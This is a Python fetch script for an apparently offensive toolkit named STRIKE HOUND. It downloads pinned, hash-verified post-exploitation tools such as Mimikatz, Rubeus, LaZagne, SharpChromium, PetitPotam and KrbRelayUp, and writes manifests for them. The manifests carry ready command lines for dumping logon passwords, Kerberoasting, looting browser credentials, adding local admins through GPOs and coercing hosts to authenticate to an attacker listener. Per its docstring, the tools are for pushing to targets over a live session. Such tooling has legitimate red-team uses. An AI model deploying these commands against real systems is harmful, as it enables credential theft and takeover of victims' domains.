#!/usr/bin/env python3
"""Fetch the pinned STRIKE HOUND toolbox catalog from upstream GitHub repos.

    python fetch.py                 # download + verify everything into tools/<id>/
    python fetch.py --only ldap     # comma-separated ids; or --only "mimikatz,rubeus"
    python fetch.py --cache DIR     # reuse downloaded files from DIR/<id>/<file>

Every source file is checked against a pinned SHA-256 before anything is
written. Each entry produces tools/<id>/manifest.json plus the one artifact
file that the core streams to a target over a live session (`push-tool`).
A fetch mismatch aborts the run without touching the tool directory.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import ssl
import sys
import urllib.request
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
UA = {"User-Agent": "strikehound-toolbox-fetch/0.1"}
CTX = ssl.create_default_context()

SC_REPO = "Flangvik/SharpCollection"
SC_SHA = "9f50041f5fa8958335a665519a7e8a79fcc4cad6"
SC_ROOT = f"https://raw.githubusercontent.com/{SC_REPO}/{SC_SHA}/NetFramework_4.7_Any/"
SC_SOURCE = f"https://github.com/{SC_REPO}"
SC_ARTIFACT = "SharpCollection-NetFramework_4.7_Any.zip"
SC_ARTIFACT_SHA = "7b789e2b082186b004c117bf59c3ee025a48f35f10dc0d94069ce94e4279731b"


def spec(tid, name, description, artifact, run, source, ref, **kw):
    entry = {
        "id": tid,
        "name": name,
        "description": description,
        "entry": artifact,
        "run": run,
        "artifact": artifact,
        "source": source,
        "ref": ref,
    }
    entry.update(kw)
    return entry


def sc(tid, name, description, exe, run, upstream, sha, **kw):
    """An x64 .NET binary built from `upstream` and served via SharpCollection."""
    return spec(
        tid, name, description, exe, run,
        SC_SOURCE, SC_SHA, fetch=exe, url=SC_ROOT + exe, sha256=sha, upstream=upstream, **kw
    )


def raw(tid, name, description, artifact, run, source, ref, url, sha, **kw):
    return spec(
        tid, name, description, artifact, run, source, ref,
        fetch=artifact, url=url, sha256=sha, **kw
    )


SC_GHOSTPACK = "https://github.com/GhostPack/"

TOOLS = [
    spec(
        "mimikatz", "Mimikatz",
        "Credential extraction: sekurlsa logon passwords, Kerberos tickets, SAM/LSA secrets, DPAPI, pass-the-hash. x64 build from the 2.2.0 trunk zip.",
        "mimikatz.exe",
        '"{dir}\\mimikatz.exe" "privilege::debug" "sekurlsa::logonpasswords" exit',
        "https://github.com/gentilkiwi/mimikatz", "2.2.0-20220919",
        fetch="mimikatz_trunk.zip", extract="x64/mimikatz.exe",
        url="https://github.com/gentilkiwi/mimikatz/releases/download/2.2.0-20220919/mimikatz_trunk.zip",
        sha256="7accd179e8a6b2fc907e7e8d087c52a7f48084852724b03d25bebcada1acbca5",
    ),
    sc(
        "rubeus", "Rubeus",
        "Kerberos abuse toolkit (GhostPack): Kerberoasting, AS-REP roasting, ticket requests, pass-the-ticket, S4U2Self/4Proxy, RBCD, unconstrained delegation abuse.",
        "Rubeus.exe", '"{dir}\\Rubeus.exe" kerberoast /outfile:hashes.txt',
        SC_GHOSTPACK + "Rubeus", "aaeb69f93cfbbcb481b50157531d1f8a38fb13723262d49fe3a945361ba5a8b1",
    ),
    spec(
        "sharphound", "SharpHound",
        "BloodHound collector (C#): walks sessions, ACLs, trusts, GPOs and ADCS and writes a zip ready for BloodHound import.",
        "SharpHound.exe",
        '"{dir}\\SharpHound.exe" -c All --zipfilename loot.zip',
        "https://github.com/SpecterOps/SharpHound", "v2.18.0",
        fetch="SharpHound_v2.18.0_windows_x86.zip", extract="SharpHound.exe",
        url="https://github.com/SpecterOps/SharpHound/releases/download/v2.18.0/SharpHound_v2.18.0_windows_x86.zip",
        sha256="e2338709ee9d4b11c17ae965dfec121a97927c4510b0a32f7a48e5b0a082c169",
    ),
    raw(
        "sharpview", "SharpView",
        ".NET port of PowerView: AD enumeration without PowerShell (users, groups, computers, ACLs, trusts, GPOs, shares).",
        "SharpView.exe", '"{dir}\\SharpView.exe" Get-DomainUser',
        "https://github.com/tevora-threat/SharpView", "b60456286b41bb055ee7bc2a14d645410cca9b74",
        "https://raw.githubusercontent.com/tevora-threat/SharpView/b60456286b41bb055ee7bc2a14d645410cca9b74/Compiled/SharpView.exe",
        "c0621954bd329b5cabe45e92b31053627c27fa40853beb2cce2734fa677ffd93",
    ),
    raw(
        "powerview", "PowerView",
        "PowerSploit Recon module: domain, user, group, computer, ACL, trust, GPO and share enumeration in PowerShell.",
        "PowerView.ps1",
        "powershell -NoP -ExecutionPolicy Bypass -Command \". '{dir}\\PowerView.ps1'; Get-DomainUser -Domain {domain}\"",
        "https://github.com/PowerShellMafia/PowerSploit", "d943001a7defb5e0d1657085a77a0e78609be58f",
        "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/d943001a7defb5e0d1657085a77a0e78609be58f/Recon/PowerView.ps1",
        "507e8666c239397561c58609f7ea569c9c49ddbb900cd260e7e42b02d03cfd87",
    ),
    sc(
        "seatbelt", "Seatbelt",
        "Host situational awareness (GhostPack): 100+ checks covering system, users, processes, AV, firewall, Wi-Fi, browser data and patches.",
        "Seatbelt.exe", '"{dir}\\Seatbelt.exe" -group=all -full',
        SC_GHOSTPACK + "Seatbelt", "b1aa3540d33e0d73cfb1d7f4a1f0eacd23fb111f163ac0a53fed0692297c1601",
    ),
    sc(
        "sharpup", "SharpUp",
        "Privilege escalation checks (GhostPack): modifiable service binaries, unquoted paths, weak service ACLs, AlwaysInstallElevated, registry autoruns.",
        "SharpUp.exe", '"{dir}\\SharpUp.exe" audit',
        SC_GHOSTPACK + "SharpUp", "5f20217b95a128e33a5a544c6f0af5343c426e976c773eb762d87afeb2c735ab",
    ),
    raw(
        "winpeas", "WinPEAS",
        "PEASS-ng Windows privilege escalation enumeration (x64): services, tokens, credentials, AV, scheduled tasks, registry, files.",
        "winPEASx64.exe", '"{dir}\\winPEASx64.exe"',
        "https://github.com/peass-ng/PEASS-ng", "20261216-710a5638",
        "https://github.com/peass-ng/PEASS-ng/releases/download/20261216-710a5638/winPEASx64.exe",
        "ccebafa9010e84495848fc7e78e47c8a004c58bb9a340a5b16a67f20ae45ebcc",
    ),
    raw(
        "privesccheck", "PrivescCheck",
        "PowerShell privilege escalation audit: services, registry, DLL hijacking, credentials, scheduled tasks; -Extended adds a MITRE taxonomy.",
        "PrivescCheck.ps1",
        'powershell -NoP -ExecutionPolicy Bypass -File "{dir}\\PrivescCheck.ps1" -Extended',
        "https://github.com/itm4n/PrivescCheck", "2026.12.16-1",
        "https://github.com/itm4n/PrivescCheck/releases/download/2026.12.16-1/PrivescCheck.ps1",
        "58412e50fdde11ca38fc64312dad59602ca6eb1c1c514d614152773551448525",
    ),
    sc(
        "sharpdpapi", "SharpDPAPI",
        "DPAPI abuse (GhostPack): decrypt masterkeys, vault credentials, Chrome/Edge logins and cookies, certificates, RDP secrets and backup keys; machinetriage / triage modes.",
        "SharpDPAPI.exe", '"{dir}\\SharpDPAPI.exe" machinetriage',
        SC_GHOSTPACK + "SharpDPAPI", "9931e7e40cdbeb4aa86eaf0a9e601334db8f850c729a5037d484b5126cef8375",
    ),
    sc(
        "sharpchromium", "SharpChromium",
        "Chromium browser looting (GhostPack): saved logins, cookies (JSON) and history from Chrome/Edge profiles.",
        "SharpChromium.exe", '"{dir}\\SharpChromium.exe" logins',
        SC_GHOSTPACK + "SharpChromium", "ca16e87c3ffc6496a23618ff180b0a57ec07e290207d47e8dc7489a208bf4d85",
    ),
    raw(
        "lazagne", "LaZagne",
        "Multi-application credential dumper: browsers, Windows vault and Credential Manager, Wi-Fi, mail, git, databases and sysadmin tools.",
        "LaZagne.exe", '"{dir}\\LaZagne.exe" all',
        "https://github.com/AlessandroZ/LaZagne", "v2.4.7",
        "https://github.com/AlessandroZ/LaZagne/releases/download/v2.4.7/LaZagne.exe",
        "dc06d62ee95062e714f2566c95b8edaabfd387023b1bf98a09078b84007d5268",
    ),
    raw(
        "snaffler", "Snaffler",
        "Share crawler that hunts for juicy files: credentials, keys, configs and readable shares across the domain.",
        "Snaffler.exe", '"{dir}\\Snaffler.exe" -s -d {domain} -o snaffler.log',
        "https://github.com/SnaffCon/Snaffler", "1.0.244",
        "https://github.com/SnaffCon/Snaffler/releases/download/1.0.244/Snaffler.exe",
        "397b22a956545ba9cd5f03f0f61cb16e4760db21be97f979a5cfc059c2f854ca",
    ),
    raw(
        "donpapi", "DonPAPI",
        "Remote DPAPI looting (Python): masterkeys, Chrome/Edge credentials and cookies, Windows vault, CMs, SSH keys and Wi-Fi profiles over SMB.",
        "DonPAPI-1.2.0.zip",
        'Expand-Archive "{dir}\\DonPAPI-1.2.0.zip" -DestinationPath "{dir}\\DonPAPI" -Force; pip install "{dir}\\DonPAPI\\DonPAPI-1.2.0"; donpapi -u {domain}\\user -p pass -d {domain} --targets <targets.txt>',
        "https://github.com/login-securite/DonPAPI", "V1.2.0",
        "https://codeload.github.com/login-securite/DonPAPI/zip/refs/tags/V1.2.0",
        "53111214f1bf661abdffb33c60e14d25f6f885a4da3469e4c91c4047ec8d6ebe",
        license="GPL-3.0",
    ),
    sc(
        "sharpgpoabuse", "SharpGPOAbuse",
        "GPO abuse (FSecureLABS): append local admin rights, scheduled tasks, startup scripts or user rights to a controlled GPO.",
        "SharpGPOAbuse.exe",
        '"{dir}\\SharpGPOAbuse.exe" --AddLocalAdmin --UserAccount {domain}\\user --GPOName "Vulnerable GPO"',
        "https://github.com/FSecureLABS/SharpGPOAbuse", "dd5cf872e354f8beadb22b9a5f46ed1b15c6c1a2aa5f7dfa8a2c39238b494b32",
    ),
    sc(
        "certify", "Certify",
        "ADCS attack surface (GhostPack): enumerate CAs, templates, enrollee rights and flag ESC1-ESC8 escalation paths with /vulnerable.",
        "Certify.exe", '"{dir}\\Certify.exe" find /vulnerable',
        SC_GHOSTPACK + "Certify", "19f8744d31864991d5312abbc53a1706fd13e0a227fc42bccf6060b35bd8f5ec",
    ),
    raw(
        "certipy", "Certipy",
        "AD CS toolkit (Python, x64 build): find vulnerable templates, request/relay certificates, ESC1-ESC15, account takeover via shadow credentials and PKINIT.",
        "Certipy.exe",
        '"{dir}\\Certipy.exe" find -u user@{domain} -p "pass" -dc-ip <dc> -vulnerable -stdout',
        "https://github.com/ly4k/Certipy", "5.1.0",
        "https://github.com/ly4k/Certipy/releases/download/5.1.0/Certipy.exe",
        "c852d56ef0db5f91ee7a5f206b12c3b48dbcca6a5b85baeb0276b9816143489b",
    ),
    raw(
        "locksmith", "Locksmith",
        "AD CS security posture scanner: finds ESC1, ESC8, ESC11 and similar misconfigurations across all templates and CAs and explains the fix.",
        "Invoke-Locksmith.ps1",
        'powershell -NoP -ExecutionPolicy Bypass -File "{dir}\\Invoke-Locksmith.ps1" -Mode 0',
        "https://github.com/jakehildreth/Locksmith", "2026.12.61142",
        "https://github.com/jakehildreth/Locksmith/releases/download/2026.12.61142/Invoke-Locksmith.ps1",
        "a9278fbbf4f427826e420646497cea14185f565cb2e738c1fcb692066976505b",
    ),
    raw(
        "pspkiaudit", "PSPKIAudit",
        "PKI audit PowerShell module (GhostPack): checks ADCS ACLs, dangerous template settings, issuance policies and weak crypto.",
        "PSPKIAudit.zip",
        'Expand-Archive "{dir}\\PSPKIAudit.zip" -DestinationPath "{dir}\\PSPKIAudit" -Force; Import-Module "{dir}\\PSPKIAudit\\PSPKIAudit-*\\PSPKIAudit.psd1"; Invoke-PKIAudit',
        "https://github.com/GhostPack/PSPKIAudit", "ab1c606daf46df2e4bf413ce55d32733ad872c66",
        "https://codeload.github.com/GhostPack/PSPKIAudit/zip/ab1c606daf46df2e4bf413ce55d32733ad872c66",
        "5de70b827561940285032791bb87120c35dcfad14e68f443131fc5c2dc648cb2",
    ),
    sc(
        "grouper2", "Grouper2",
        "Group Policy analyser: parses every GPO and flags settings that open up privilege escalation or credential exposure. Upstream notes it is superseded by Group3r.",
        "Grouper2.exe", '"{dir}\\Grouper2.exe"',
        "https://github.com/l0ss/Grouper2", "52136cb222124a4b78b9cef3b9bd9e1a18a6687043597cb95138aa60bd26c76a",
    ),
    raw(
        "group3r", "Group3r",
        "Group Policy analyser (successor to Grouper2): finds exploitable GPO settings, writes to file with -o or streams to stdout with -s.",
        "Group3r.exe", '"{dir}\\Group3r.exe" -s',
        "https://github.com/Group3r/Group3r", "1.0.69",
        "https://github.com/Group3r/Group3r/releases/download/1.0.69/Group3r.exe",
        "8f71cf000b5092e214f6e52470b702ce662ad2ed0deff86c26728a0e3532ef25",
    ),
    raw(
        "adrecon", "ADRecon",
        "Active Directory report generator: collects domains, users, groups, ACLs, GPOs, trusts, DNS and more into an Excel/CSV/HTML report.",
        "ADRecon.ps1", 'powershell -NoP -ExecutionPolicy Bypass -File "{dir}\\ADRecon.ps1"',
        "https://github.com/ADRecon/ADRecon", "d2ba12c71aef40e07cfe6be6fd98e94f2406b85c",
        "https://raw.githubusercontent.com/ADRecon/ADRecon/d2ba12c71aef40e07cfe6be6fd98e94f2406b85c/ADRecon.ps1",
        "ec54e9e5802423d17f1390a25a811b7779c33d8e7ad942cd731dfd366998eccb",
    ),
    raw(
        "lapstoolkit", "LAPSToolkit",
        "LAPS auditing: finds delegated groups and extended rights that can read LAPS passwords and lists LAPS-enabled computers.",
        "LAPSToolkit.ps1",
        "powershell -NoP -ExecutionPolicy Bypass -Command \". '{dir}\\LAPSToolkit.ps1'; Find-LAPSDelegatedGroups; Find-AdmPwdExtendedRights\"",
        "https://github.com/leoloobeek/LAPSToolkit", "4560af750b740070304e72786ea9029af9f896bb",
        "https://raw.githubusercontent.com/leoloobeek/LAPSToolkit/4560af750b740070304e72786ea9029af9f896bb/LAPSToolkit.ps1",
        "cd05b7676886e560400643e3852e64483cee95f4741ec8a930c7b1f68479835a",
    ),
    sc(
        "sharpwmi", "SharpWMI",
        "WMI abuse (GhostPack): local and remote WMI queries, VBScript execution and fileless lateral movement.",
        "SharpWMI.exe", '"{dir}\\SharpWMI.exe" action=query query="select * from win32_process"',
        SC_GHOSTPACK + "SharpWMI", "2b4fc3369d0844f949e23fc14458713e321fb415f4b293c6e08a3316d7845e3e",
    ),
    raw(
        "winpwn", "WinPwn",
        "Offensive PowerShell toolkit and menu: recon, credential access, kerberoasting, session hunting, privilege escalation and PowerShell history looting.",
        "WinPwn.ps1", 'powershell -NoP -ExecutionPolicy Bypass -File "{dir}\\WinPwn.ps1"',
        "https://github.com/S3cur3Th1sSh1t/WinPwn", "cba1769c2d425a4ddeaae63d7c4441e53be59092",
        "https://raw.githubusercontent.com/S3cur3Th1sSh1t/WinPwn/cba1769c2d425a4ddeaae63d7c4441e53be59092/WinPwn.ps1",
        "1779cbbf2b1af07309016d5eb874c91a77c14015a0efc21dd174855a11738751",
    ),
    raw(
        "invoke-sessionhunter", "Invoke-SessionHunter",
        "Hunts interactive user sessions across remote hosts via remote registry and tasklist, with optional WMI fallback.",
        "Invoke-SessionHunter.ps1",
        "powershell -NoP -ExecutionPolicy Bypass -Command \". '{dir}\\Invoke-SessionHunter.ps1'; Invoke-SessionHunter -Domain {domain}\"",
        "https://github.com/Leo4j/Invoke-SessionHunter", "5c89c84cd4b2ae1493c9065e352648e34d32c296",
        "https://raw.githubusercontent.com/Leo4j/Invoke-SessionHunter/5c89c84cd4b2ae1493c9065e352648e34d32c296/Invoke-SessionHunter.ps1",
        "fc0ceb113a9dd259d3f8029f0304e4be3ba72376a1d55b101b87b8d9e9b3a11a",
    ),
    raw(
        "mailsniper", "MailSniper",
        "Exchange and Office 365 recon: mailbox search, GAL and user enumeration, OWA/EWS password spraying and PRT-based token access.",
        "MailSniper.ps1",
        "powershell -NoP -ExecutionPolicy Bypass -Command \". '{dir}\\MailSniper.ps1'; Invoke-SelfSearch -Mailbox user@{domain}\"",
        "https://github.com/dafthack/MailSniper", "855dc760eb42eb14110a0f6843b9116b400d13a2",
        "https://raw.githubusercontent.com/dafthack/MailSniper/855dc760eb42eb14110a0f6843b9116b400d13a2/MailSniper.ps1",
        "b5596dea6d2de0f0b03588d2fb781dedbe9b02bdbcd0371b77ed597c8ae9c2b7",
    ),
    raw(
        "powerupsql", "PowerUpSQL",
        "SQL Server attack framework: instance discovery, domain-linked server hunting, credential extraction, privilege escalation and OS command execution.",
        "PowerUpSQL.ps1",
        "powershell -NoP -ExecutionPolicy Bypass -Command \". '{dir}\\PowerUpSQL.ps1'; Get-SQLInstanceDomain | Get-SQLServerInfo\"",
        "https://github.com/NetSPI/PowerUpSQL", "7d73373b0751b8648a800fbeef4c00ced66eba58",
        "https://raw.githubusercontent.com/NetSPI/PowerUpSQL/7d73373b0751b8648a800fbeef4c00ced66eba58/PowerUpSQL.ps1",
        "7a34fcb1fde516f523941549830ff80443a555dd64346f5b773ede24847207d6",
    ),
    sc(
        "inveigh", "Inveigh",
        "LLMNR/NBNS/mDNS/DNS spoofing and HTTP/HTTPS/SMB/MSSQL/Proxy-Auth relay to capture NetNTLM hashes (C# rewrite).",
        "Inveigh.exe", '"{dir}\\Inveigh.exe" -Challenge 1122334455667788',
        "https://github.com/Kevin-Robertson/Inveigh", "ebf9bf76500715fe20c475140d200e76b51c400406683827eabb2ab70f9f986f",
    ),
    raw(
        "sharphoundcommon", "SharpHoundCommon",
        "Source of the SharpHound collector library (SpecterOps): LDAP, registry and local collection strategies plus the BloodHound data model, for building custom collectors.",
        "SharpHoundCommon.zip",
        'Expand-Archive "{dir}\\SharpHoundCommon.zip" -DestinationPath "{dir}\\SharpHoundCommon" -Force; dotnet build "{dir}\\SharpHoundCommon\\SharpHoundCommon-*\\SharpHoundCommon.sln"',
        "https://github.com/SpecterOps/SharpHoundCommon", "96f54e8d39f1c69c0f56011f169811089a04d7fc",
        "https://codeload.github.com/SpecterOps/SharpHoundCommon/zip/96f54e8d39f1c69c0f56011f169811089a04d7fc",
        "509df049d5112b605f55b1912b1797d6df4a8c1e41e74a016963656085ed1714",
        license="GPL-3.0",
    ),
    spec(
        "sharpcollection", "SharpCollection",
        "Prebuilt .NET 4.7 AnyCPU offensive toolkit (101 binaries: Rubeus, Seatbelt, Certify, Whisker, SharpChisel, SharpHound, SharpUp, winPEAS and more).",
        SC_ARTIFACT,
        'Expand-Archive "{dir}\\SharpCollection-NetFramework_4.7_Any.zip" -DestinationPath "{dir}\\SharpCollection" -Force',
        SC_SOURCE, SC_SHA,
        sharpcollection=True,
    ),
    raw(
        "purplesharp", "PurpleSharp",
        "Adversary simulation playbook runner for purple teaming: executes ATT&CK techniques locally or remotely against a target host.",
        "PurpleSharp_x64.exe", '"{dir}\\PurpleSharp_x64.exe" play --computername {hostname} --technique T1033',
        "https://github.com/mvelazc0/PurpleSharp", "v1.3",
        "https://github.com/mvelazc0/PurpleSharp/releases/download/v1.3/PurpleSharp_x64.exe",
        "a3fcbdc6ba2d67a65ba3d0802a68551762f3a17e10c0f73ee517764e713e55ce",
    ),
    sc(
        "krbrelayup", "KrbRelayUp",
        "Kerberos relay-to-LDAP privilege escalation: coerces local machine auth, relays it to LDAP and abuses RBCD/shadow credentials for SYSTEM or a ticket.",
        "KrbRelayUp.exe", '"{dir}\\KrbRelayUp.exe" relay -d {domain} -cn {hostname}$ -c -cp "Passw0rd!"',
        "https://github.com/Dec0ne/KrbRelayUp", "f504340404e40fea29f2beb71c114ce3d310ca80631aff7c0f0c19198da897d4",
    ),
    raw(
        "coercer", "Coercer",
        "Automatic coercion scanner and exploit: sweeps 20+ MS-RPC methods (PetitPotam, PrinterBug, DFSCoerce, MSEven and more) and reports which ones make the target authenticate.",
        "Coercer-2.4.3.zip",
        'Expand-Archive "{dir}\\Coercer-2.4.3.zip" -DestinationPath "{dir}\\Coercer" -Force; pip install -r "{dir}\\Coercer\\Coercer-2.4.3\\requirements.txt"; python "{dir}\\Coercer\\Coercer-2.4.3\\Coercer.py" coerce -t <target> -l <listener>',
        "https://github.com/p0dalirius/Coercer", "2.4.3",
        "https://codeload.github.com/p0dalirius/Coercer/zip/refs/tags/2.4.3",
        "db3ebf6b95147b54ec942661db264369c9a1a1101a3d3a9ca763a71ee385f0c1",
    ),
    raw(
        "petitpotam", "PetitPotam",
        "EFSRPC coercion: makes an unauthenticated (or authenticated) remote host authenticate to an attacker-controlled SMB/HTTP listener.",
        "PetitPotam.exe", '"{dir}\\PetitPotam.exe" <captureServerIP> <targetServerIP>',
        "https://github.com/topotam/PetitPotam", "c5d5221dc5e6aac3bc7de97a34fa8d89c2f1900b",
        "https://raw.githubusercontent.com/topotam/PetitPotam/c5d5221dc5e6aac3bc7de97a34fa8d89c2f1900b/PetitPotam.exe",
        "441cb0576151b2e5b5127be72a5bcdf3577a596f0a4e1f2c6836248fe07eb818",
    ),
    raw(
        "dfscoerce", "DFSCoerce",
        "MS-DFSNM coercion via NetrDfsRemoveStdRoot: triggers NetNTLM authentication from a Windows host to a listener (Python impacket).",
        "dfscoerce.py", 'python "{dir}\\dfscoerce.py" -u user -p pass -d {domain} <listener> <target>',
        "https://github.com/Wh04m1001/DFSCoerce", "e6f50871f17a881039afad9836a136db17d30d2b",
        "https://raw.githubusercontent.com/Wh04m1001/DFSCoerce/e6f50871f17a881039afad9836a136db17d30d2b/dfscoerce.py",
        "e96866e35932ab4054f155a23ced4b3247675e29e16bd2ec70611095c93afb2b",
    ),
    raw(
        "roadtools", "ROADtools",
        "Entra ID / Azure AD recon framework (Dirk-jan Mollema): roadlib, roadrecon (gather + GUI) and roadtx token exchange, installed from the source tree.",
        "ROADtools.zip",
        'Expand-Archive "{dir}\\ROADtools.zip" -DestinationPath "{dir}\\ROADtools" -Force; pip install "{dir}\\ROADtools\\ROADtools-*\\roadlib" "{dir}\\ROADtools\\ROADtools-*\\roadrecon"; roadrecon auth -u user@tenant',
        "https://github.com/dirkjanm/ROADtools", "e8477288dfb344aa82a0215431951339578d01d7",
        "https://codeload.github.com/dirkjanm/ROADtools/zip/e8477288dfb344aa82a0215431951339578d01d7",
        "8857b3fb7e6d11a467ad3abe27372a91a86e2abbaa6bcda7bd617d6466f2927d",
        license="MIT",
    ),
    raw(
        "aadinternals", "AADInternals",
        "Azure AD / Entra ID and Office 365 toolkit (Nestori Syynimaa): tenant recon, token and PRT abuse, ADFS and Seamless SSO attacks, password spray, user creation.",
        "AADInternals.zip",
        'Expand-Archive "{dir}\\AADInternals.zip" -DestinationPath "{dir}\\AADInternals" -Force; Import-Module "{dir}\\AADInternals\\AADInternals-*\\AADInternals.psd1"; Get-AADIntTenantDomains -Domain {domain}',
        "https://github.com/Gerenios/AADInternals", "13f207d9ec08761ac85d9fb1311ecb719e25add4",
        "https://codeload.github.com/Gerenios/AADInternals/zip/13f207d9ec08761ac85d9fb1311ecb719e25add4",
        "721fb63b68cdac2791e0090ea69ad0c2b10d6cd4c0cc2c8e8789b81cf6532b30",
        license="MIT",
    ),
    raw(
        "bloodhound-ingestor", "BloodHound Ingestor",
        "BloodHound.py: Python ingestors for on-prem AD (all collectors) and Azure (BloodHound CE), installable from the source tree.",
        "BloodHound.py-1.0.1.zip",
        'Expand-Archive "{dir}\\BloodHound.py-1.0.1.zip" -DestinationPath "{dir}\\BloodHound.py" -Force; pip install "{dir}\\BloodHound.py\\BloodHound.py-1.0.1"; bloodhound-python -d {domain} -u user -p pass -ns <dc> -c All',
        "https://github.com/dirkjanm/BloodHound.py", "v1.0.1",
        "https://codeload.github.com/dirkjanm/BloodHound.py/zip/refs/tags/v1.0.1",
        "9c0ae5f3d5b29345316a9c2a929b5ae0f41c881fb07a8c30d1c9873f585bb337",
        license="MIT",
    ),
    {
        "id": "forestdruid",
        "name": "Forest Druid",
        "description": "Attack-path discovery for Active Directory. Commercial product by Semperis: no public GitHub repository or binary release exists, so there is nothing to fetch or push.",
        "source": "https://www.semperis.com/forest-druid/",
        "ref": "",
        "unavailable": "no public GitHub repository or binary release - Forest Druid is a commercial Semperis product (semperis.com/forest-druid)",
    },
]

# Keep the three in-tree native PowerShell helpers; they live in
# tools/<id>/ already and only need their manifests refreshed.
NATIVE = {"adcs", "adinfo", "getuserspns"}


def sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def download(url: str, timeout: int = 180) -> bytes:
    req = urllib.request.Request(url, headers=UA)
    with urllib.request.urlopen(req, timeout=timeout, context=CTX) as r:
        return r.read()


def fetch_sharpcollection(cache_dir):
    """Repack NetFramework_4.7_Any at the pinned commit (GitHub zipballs carry
    the whole repo including every framework; this fetches only that folder)."""
    tree_url = f"https://api.github.com/repos/{SC_REPO}/git/trees/{SC_SHA}?recursive=1"
    req = urllib.request.Request(
        tree_url,
        headers={"User-Agent": "strikehound-toolbox-fetch", "Accept": "application/vnd.github+json"},
    )
    with urllib.request.urlopen(req, timeout=60, context=CTX) as r:
        tree = json.loads(r.read().decode())
    blobs = [x for x in tree["tree"] if x["type"] == "blob" and x["path"].startswith("NetFramework_4.7_Any/")]
    blobs.sort(key=lambda x: x["path"])
    if not blobs:
        raise RuntimeError("SharpCollection tree returned no NetFramework_4.7_Any blobs")
    import io

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        for b in blobs:
            rel = b["path"].split("/", 1)[1]
            raw = f"https://raw.githubusercontent.com/{SC_REPO}/{SC_SHA}/{b['path']}"
            data = download(raw)
            if len(data) != b.get("size"):
                raise RuntimeError(f"size mismatch for {b['path']}: {len(data)} vs {b.get('size')}")
            zi = zipfile.ZipInfo("NetFramework_4.7_Any/" + rel, date_time=(2026, 1, 1, 0, 0, 0))
            zi.external_attr = 0o644 << 16
            zi.compress_type = zipfile.ZIP_DEFLATED
            z.writestr(zi, data)
    return buf.getvalue()


def manifest_for(t: dict) -> dict:
    m = {
        "name": t["name"],
        "description": t["description"],
        "entry": t["entry"],
        "run": t["run"],
        "artifact": t["artifact"],
        "source": t["source"],
        "ref": t["ref"],
        "requires": [t["artifact"]],
    }
    for key in ("upstream", "license"):
        if t.get(key):
            m[key] = t[key]
    return m


def do_tool(t: dict, cache_dir, only: set[str]) -> bool:
    tid = t["id"]
    out_dir = os.path.join(HERE, tid)
    os.makedirs(out_dir, exist_ok=True)
    manifest_path = os.path.join(out_dir, "manifest.json")

    if "unavailable" in t:
        m = {"name": t["name"], "description": t["description"], "source": t["source"], "unavailable": t["unavailable"]}
        with open(manifest_path, "w", encoding="utf-8", newline="\n") as f:
            json.dump(m, f, indent=2)
            f.write("\n")
        print(f"--- {tid:22s} unavailable: {t['unavailable']}")
        return True

    artifact = t["artifact"]
    fetch_name = t.get("fetch", artifact)
    cache_path = os.path.join(cache_dir, tid, fetch_name) if cache_dir else None
    if cache_path and os.path.isfile(cache_path):
        src = open(cache_path, "rb").read()
        origin = f"cache {cache_path}"
    elif t.get("sharpcollection"):
        src = fetch_sharpcollection(cache_dir)
        origin = "github tree+raw repack"
    else:
        src = download(t["url"])
        origin = t["url"]

    want = t.get("sha256") or (SC_ARTIFACT_SHA if t.get("sharpcollection") else None)
    got = sha256_bytes(src)
    if not want:
        raise RuntimeError(f"{tid}: no pinned sha256 for {fetch_name}")
    if got != want:
        raise RuntimeError(f"{tid}: sha256 mismatch for {fetch_name}: got {got}, pinned {want}")

    if "extract" in t:
        import io

        with zipfile.ZipFile(io.BytesIO(src)) as z:
            data = z.read(t["extract"])
    else:
        data = src

    if len(data) > 64 * 1024 * 1024:
        raise RuntimeError(f"{tid}: artifact {len(data)} B exceeds the 64 MB push limit")

    out_path = os.path.join(out_dir, artifact)
    with open(out_path, "wb") as f:
        f.write(data)
    with open(manifest_path, "w", encoding="utf-8", newline="\n") as f:
        json.dump(manifest_for(t), f, indent=2)
        f.write("\n")
    print(f"OK  {tid:22s} {artifact:42s} {len(data)/1048576:7.2f} MB  {sha256_bytes(data)[:16]}  ({origin[:60]})")
    return True


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="Fetch the pinned STRIKE HOUND toolbox catalog")
    ap.add_argument("--only", default="", help="comma-separated tool ids")
    ap.add_argument("--cache", default="", help="directory of pre-downloaded <id>/<file> inputs")
    args = ap.parse_args(argv)

    only = {x.strip() for x in args.only.split(",") if x.strip()}
    known = {t["id"] for t in TOOLS} | NATIVE
    unknown = only - known
    if unknown:
        print(f"unknown tool ids: {', '.join(sorted(unknown))}", file=sys.stderr)
        return 2

    ok = failed = 0
    for t in TOOLS:
        if only and t["id"] not in only:
            continue
        try:
            do_tool(t, os.path.abspath(args.cache) if args.cache else None, only)
            ok += 1
        except Exception as e:  # noqa: BLE001 - report each failure and keep going
            print(f"FAIL {t['id']}: {e}", file=sys.stderr)
            failed += 1
    print(f"done: {ok} ok, {failed} failed, {len(TOOLS)} catalog entries (+{len(NATIVE)} native helpers in-tree)")
    return 1 if failed else 0


if __name__ == "__main__":
    raise SystemExit(main())
